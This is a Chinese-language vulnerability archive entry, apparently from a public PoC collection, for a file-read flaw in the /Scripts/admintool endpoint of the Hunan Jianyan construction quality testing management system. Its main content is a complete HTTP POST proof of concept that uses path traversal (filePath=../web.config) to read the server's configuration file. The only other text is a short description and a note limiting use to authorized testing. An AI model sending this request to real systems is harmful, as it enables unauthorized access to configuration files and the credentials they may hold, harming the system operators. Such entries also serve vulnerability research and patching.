---
title: 建研建设工程质量检测信息管理系统 /Scripts/admintool 文件读取漏洞
cve: ''
severity: 中危
type: HW-2023,文件读取,HW-2025
vendor: ''
product: 建研建设工程质量检测信息管理系统
published: '2025-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#Hunan
biupoc_url: https://poc.biu.life/ti/zP0AkythJ9zcvMQ826yvRVsADpZrdio9WOKoECJgqzej-PqqDUKHk9KkBJ9tpXk2J6VQChBf4GpeFayyXc10TM8ZAoiFOCOY3jOoloiHJtPzfna83Wo06Y75R6rQPrVuyJ9X4nNhISkH3EGXwmROwZs
references:
- https://blog.csdn.net/qq_44905116/article/details/142092483
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9F/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94-%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9F%20admintool%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://nosec.org/m/share/5904.html
- https://cn-sec.com/archives/2505091.html
- https://www.mhtsec.com/298/
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94-%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9F%20admintool%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://deded.de/archives/dc35d4d1-7ccf-474f-a09a-414b5739d237
---

# 建研建设工程质量检测信息管理系统 /Scripts/admintool 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zP0AkythJ9zcvMQ826yvRVsADpZrdio9WOKoECJgqzej-PqqDUKHk9KkBJ9tpXk2J6VQChBf4GpeFayyXc10TM8ZAoiFOCOY3jOoloiHJtPzfna83Wo06Y75R6rQPrVuyJ9X4nNhISkH3EGXwmROwZs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：HW-2023,文件读取,HW-2025
- **影响产品**：建研建设工程质量检测信息管理系统
- **收录日期**：2025-07-24
- **PoC 状态**：Public

## 描述

湖南建研信息工程质量检测系统是一款能够实现检验工作的计算机化和网络化管理的软件，基本实现检测数据的自动采集，确保检验数据的公正性、科学性和准确性，确保检验报告的规范性和权威性，确保检验工作的高效率和服务的及时性。湖南建研信息工程质量检测系统 /Scripts/admintool 接口处存在文件读取漏洞，未授权的攻击者可通过此漏洞获取敏感信息，导致信息泄露。

## PoC

```http
POST /Scripts/admintool?type=file HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/37.0.2049.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: close
Content-Type: application/x-www-form-urlencoded
Accept-Encoding: gzip, deflate, br

filePath=../web.config
```

独立文件：[`pocs/2025/2025_建研建设工程质量检测信息管理系统-scripts-admintool-文件读取漏洞.http`](../../pocs/2025/2025_建研建设工程质量检测信息管理系统-scripts-admintool-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Hunan
- https://blog.csdn.net/qq_44905116/article/details/142092483
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9F/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94-%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9F%20admintool%20%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96.md
- https://nosec.org/m/share/5904.html
- https://cn-sec.com/archives/2505091.html
- https://www.mhtsec.com/298/
- https://github.com/0day404/HV-2024-POC/blob/main/%E6%B9%96%E5%8D%97%E5%BB%BA%E7%A0%94-%E6%A3%80%E6%B5%8B%E7%B3%BB%E7%BB%9F%20admintool%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0.md
- https://deded.de/archives/dc35d4d1-7ccf-474f-a09a-414b5739d237
